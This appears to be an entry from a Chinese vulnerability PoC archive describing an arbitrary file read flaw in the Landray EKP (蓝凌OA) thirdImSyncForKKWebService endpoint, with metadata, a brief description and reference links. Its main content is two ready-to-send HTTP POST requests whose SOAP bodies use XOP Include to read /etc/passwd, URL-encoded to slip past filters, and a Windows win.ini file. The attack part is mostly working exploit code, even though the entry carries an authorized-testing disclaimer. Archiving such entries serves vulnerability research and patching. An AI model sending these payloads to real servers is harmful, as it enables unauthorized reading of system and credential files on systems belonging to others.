---
title: 蓝凌OA thirdImSyncForKKWebService 任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: landray
product: 蓝凌EKP
published: '2024-12-16'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/730ef221-ccc9-473f-9d06-27a5017c4163
biupoc_url: https://poc.biu.life/ti/-zFJmfdydaozX94dSQ9r3faYtiw0RVsfiT4aQefpI0gkRt1YddCFvUn9xLbYLZgl3IURWvh3P4MstrZNi9UnD2xSg3-r4HsKjYWbWhw3g3cgAvvXnyjD
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3thirdImSyncForKKWebService%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1868489949815029761
- https://www.cnblogs.com/Domren/articles/18748385
- https://cn-sec.com/archives/3524591.html
- https://cn-sec.com/archives/3603227.html
- https://github.com/adysec/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
---

# 蓝凌OA thirdImSyncForKKWebService 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-zFJmfdydaozX94dSQ9r3faYtiw0RVsfiT4aQefpI0gkRt1YddCFvUn9xLbYLZgl3IURWvh3P4MstrZNi9UnD2xSg3-r4HsKjYWbWhw3g3cgAvvXnyjD) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：蓝凌EKP
- **收录日期**：2024-12-16
- **PoC 状态**：Public

## 描述

文件读取漏洞是指攻击者通过某种方式获取对系统文件的读取权限，从而访问敏感信息，如配置文件、源代码、用户数据等。这种漏洞通常是由于应用程序未正确实施权限控制或者未对用户输入进行充分过滤和验证导致的。

## PoC

```http
POST /sys/webservice/thirdImSyncForKKWebService HTTP/1.1
Host:
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/34.0.1847.137 Safari/4E423F
Connection: close
Content-Length: 633
Content-Type: multipart/related; boundary=aic4ddii0acc4ogaqgha
Accept-Encoding: gzip, deflate, br
 
--aic4ddii0acc4ogaqgha
Content-Disposition: form-data; name="message"
Content-Type: text/plain; charset=ISO-8859-1 Content-Transfer-Encoding: 8bit
 
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/%22 xmlns:web="http://webservice.kk.im.third.kmss.landray.com/%22> <soapenv:Header/> <soapenv:Body> <web:getTodo> <arg0> <otherCond>1</otherCond> <pageNo>1</pageNo> <rowSize>1</rowSize> <targets>1</targets> <type><xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include%22 href="file:///e%74c%2fpa%73%73wd"/></type> </arg0> </web:getTodo> </soapenv:Body> </soapenv:Envelope>
--aic4ddii0acc4ogaqgha--
 
 
POST /sys/webservice/thirdImSyncForKKWebService HTTP/1.1
Host:
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/34.0.1847.137 Safari/4E423F
Connection: close
Content-Length: 632
Content-Type: multipart/related; boundary=aic4ddii0acc4ogaqgha
Accept-Encoding: gzip, deflate, br
 
--aic4ddii0acc4ogaqgha
Content-Disposition: form-data; name="message"
Content-Type: text/plain; charset=ISO-8859-1 Content-Transfer-Encoding: 8bit
 
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/%22 xmlns:web="http://webservice.kk.im.third.kmss.landray.com/%22> <soapenv:Header/> <soapenv:Body> <web:getTodo> <arg0> <otherCond>1</otherCond> <pageNo>1</pageNo> <rowSize>1</rowSize> <targets>1</targets> <type><xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include%22 href="file:///c:windows/win.in"/></type> </arg0> </web:getTodo> </soapenv:Body> </soapenv:Envelope>
--aaic4ddii0acc4ogaqgha--
```

独立文件：[`pocs/2024/2024_蓝凌oa-thirdimsyncforkkwebservice-任意文件读取漏洞.http`](../../pocs/2024/2024_蓝凌oa-thirdimsyncforkkwebservice-任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/730ef221-ccc9-473f-9d06-27a5017c4163
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3thirdImSyncForKKWebService%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1868489949815029761
- https://www.cnblogs.com/Domren/articles/18748385
- https://cn-sec.com/archives/3524591.html
- https://cn-sec.com/archives/3603227.html
- https://github.com/adysec/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
